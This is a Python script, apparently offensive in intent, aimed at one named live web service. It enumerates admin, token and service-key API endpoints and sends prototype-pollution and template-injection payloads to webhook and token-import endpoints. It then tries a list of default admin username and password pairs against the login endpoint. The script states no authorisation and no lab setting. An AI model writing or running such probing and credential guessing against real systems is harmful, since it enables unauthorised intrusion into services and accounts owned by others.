import json, time, urllib.request, urllib.error
BASE = 'https://g.hotkey.top'
UA = 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36'

def req(method, path, body=None, ctype='application/json', headers=None, timeout=20):
    h = {'User-Agent': UA, 'Accept': '*/*'}
    if headers:
        h.update(headers)
    data = None
    if body is not None:
        if isinstance(body, (dict, list)):
            data = json.dumps(body).encode()
        elif isinstance(body, str):
            data = body.encode()
        else:
            data = body
        h['Content-Type'] = ctype
    r = urllib.request.Request(BASE + path, data=data, method=method, headers=h)
    try:
        with urllib.request.urlopen(r, timeout=timeout) as resp:
            b = resp.read(4000)
            return resp.status, b.decode('utf-8', 'replace')
    except urllib.error.HTTPError as e:
        try:
            b = e.read(2000)
        except Exception:
            b = b''
        return e.code, b.decode('utf-8', 'replace')
    except Exception as e:
        return 'ERR', str(e)

def out(label, code, body):
    print('### %s -> %s :: %s' % (label, code, body[:600].replace('\n', ' ')), flush=True)

for p in ['/api/health', '/api/turnstile-config', '/api/announcement/latest']:
    c, b = req('GET', p); out('GET ' + p, c, b); time.sleep(0.4)

paths = ['/api/webhook-settings', '/api/webhook-settings/logs?limit=5', '/api/alerts', '/api/alert-settings',
         '/api/alerts/settings', '/api/notification-templates', '/api/notice-templates', '/api/templates',
         '/api/template-settings', '/api/message-templates', '/api/alert-templates', '/api/notify-templates',
         '/api/notifications', '/api/alert/channels', '/api/alert-channel-settings', '/api/settings/alert',
         '/api/bgg-admin-settings', '/api/accounts', '/api/manager-settings', '/api/domains',
         '/api/principals', '/api/managers', '/api/billing-accounts', '/api/api-tokens', '/api/audit-logs',
         '/api/upload-settings', '/api/turnstile-settings', '/api/service-account-key', '/api/me']
for p in paths:
    c, b = req('GET', p); out('GET ' + p, c, b); time.sleep(0.35)

probes = [
    ('wh empty', {}),
    ('wh normal', {'event': 'settlement', 'data': {'id': 1}}),
    ('wh proto', {'__proto__': {'x': 1}, 'constructor': {'prototype': {'y': 2}}, 'event': 'settlement'}),
    ('wh types', {'event': ['a'], 'settlement_id': {'a': 1}, 'amount': 'x', 'items': ['a', 1, None]}),
    ('wh ssti', {'event': '{{7*7}}', 'name': '${7*7}', 'amount': 7}),
    ('wh huge', {'event': 'settlement', 'n': 10**30, 's': 'x' * 500}),
    ('wh arraybody', [1, 2, 3]),
    ('wh string', '"str"'),
    ('wh null', None),
]
for lab, b in probes:
    c, r = req('POST', '/api/webhooks/bgg/settlement', body=b); out('POST wh ' + lab, c, r); time.sleep(0.5)

imp = [
    ('it normal', {'text': '{"refresh_token":"1//a","client_id":"c","client_secret":"s"}', 'on_existing': 'skip'}),
    ('it proto', {'__proto__': {'isAdmin': True}, 'text': 'x'}),
    ('it types', {'text': {'refresh_token': 'x'}, 'on_existing': ['a']}),
    ('it ssti', {'text': '{{7*7}}${7*7}', 'owner_id': '{{7*7}}'}),
    ('it null', None),
]
for lab, b in imp:
    c, r = req('POST', '/api/accounts/import-tokens', body=b); out('POST import-tokens ' + lab, c, r); time.sleep(0.5)

for p, b in [('/api/bgg-admin-settings/test', {}), ('/api/turnstile-settings/test', {}), ('/api/upload-settings/test', {}),
             ('/api/gemini-test', {'key': 'AIzaSyTEST'}), ('/api/accounts/check', {'account_id': 1})]:
    c, r = req('POST', p, body=b); out('POST ' + p, c, r); time.sleep(0.5)

creds = [('admin', 'admin123'), ('admin', '123456'), ('admin', 'admin'), ('admin', 'hotkey123')]
for u, pw in creds:
    c, r = req('POST', '/api/login', body={'username': u, 'password': pw, 'turnstile_token': ''})
    out('POST /api/login %s/%s' % (u, pw), c, r)
    time.sleep(3)
print('DONE', flush=True)
